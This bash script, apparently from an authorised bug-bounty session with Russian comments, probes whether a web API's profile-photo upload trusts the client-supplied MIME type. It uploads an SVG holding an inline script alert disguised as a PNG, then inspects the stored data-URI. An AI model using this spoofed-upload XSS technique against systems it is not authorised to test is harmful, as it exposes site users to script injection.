#!/usr/bin/env bash
# upload_mime_matrix.sh — Шаг 7.2b: чей MIME попадает в data-URI?
#
# Развилка после 7.2: SVG прошёл, но неясно, откуда сервер взял "image/svg+xml":
#   (1) из Content-Type клиента  -> можно подсунуть SVG под видом image/png;
#   (2) из finfo/разбора файла   -> MIME всегда отражает реальное содержимое.
#
# Разграничивающие запросы (по одному, паузы):
#   E: содержимое SVG, но filename=x.png + type=image/png
#   F: содержимое PNG, но filename=x.svg + type=image/svg+xml
# Затем откат на эталонный PNG.
# Usage: bash _tools/upload_mime_matrix.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh

H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
JWT="${MR_ACC1_JWT:-}"
[ -z "$JWT" ] && { echo "no MR_ACC1_JWT" >&2; exit 1; }

OUT="_session/_tmp/upload_mime_matrix.txt"
W=/tmp/mr72b; rm -rf "$W"; mkdir -p "$W"; : > "$OUT"
log() { echo "$@" | tee -a "$OUT"; }

cat > "$W/a.svg" <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"><script>alert('MR72B_SVG')</script><rect width="20" height="20" fill="#3c3"/></svg>
SVG
printf 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8DwHwAFAAH/q842iQAAAABJRU5ErkJggg==' | base64 -d > "$W/ok.png"
log "E content=$(file -b "$W/a.svg")  F content=$(file -b "$W/ok.png")"

prof() { curl -s -m 40 -g -H "Authorization: Bearer $JWT" -H "$H_BB" "$API/user/profile" -o "$W/p_$1.json" -w '%{http_code}'; }
msg()  { python3 -c "import json,sys
try: d=json.load(open(sys.argv[1])); print(str(d.get('message') or d.get('status')))
except Exception: print('(not json)')" "$1"; }
imgmime() { python3 - "$1" <<'PY'
import json,sys,base64
try:
    d=json.load(open(sys.argv[1])); img=(d.get('data') or {}).get('image') or ''
except Exception: print("ERR"); raise SystemExit
if img.startswith('data:'):
    head,_,b64=img.partition(','); m=head[5:].split(';')[0]
    try: raw=base64.b64decode(b64+'===')
    except Exception: raw=b''
    print(f"mime={m} bytes={len(raw)} script={'yes' if b'<script' in raw.lower() else 'no'} pngmagic={'yes' if raw[:8]==b'\\x89PNG\\r\\n\\x1a\\n' else 'no'}")
else:
    print(f"image_url={img[:60]!r}")
PY
}

code=$(prof before); NAME=$(python3 -c "import json;print((json.load(open('$W/p_before.json')).get('data') or {}).get('name') or '')")
log ""; log "### before http=$code name=$NAME"; sleep 3

t() { # t <label> <file> <filename> <ctype>
  local label=$1 file=$2 fn=$3 ct=$4
  log ""; log "### $label: content=$(basename "$file") as filename=$fn type=$ct"
  local c
  c=$(curl -s -m 60 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
      -F "ProfileForm[name]=$NAME" \
      -F "ProfileForm[photo_upload]=@$file;filename=$fn;type=$ct" \
      "$API/user/update" -o "$W/u_$label.json" -w '%{http_code}')
  log "update_http=$c message=$(msg "$W/u_$label.json")"
  sleep 4
  local pc; pc=$(prof "after_$label"); log "profile_http=$pc $(imgmime "$W/p_after_$label.json")"
  sleep 3
}

t E "$W/a.svg"  x.png "image/png"
t F "$W/ok.png" x.svg "image/svg+xml"

log ""; log "### restore PNG baseline"
c=$(curl -s -m 60 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
    -F "ProfileForm[name]=$NAME" \
    -F "ProfileForm[photo_upload]=@$W/ok.png;filename=probe.png;type=image/png" \
    "$API/user/update" -o "$W/u_R.json" -w '%{http_code}')
log "restore_http=$c message=$(msg "$W/u_R.json")"; sleep 3
pc=$(prof final); log "final profile_http=$pc $(imgmime "$W/p_final.json")"
log ""; log "=== END $(date -Is) ==="
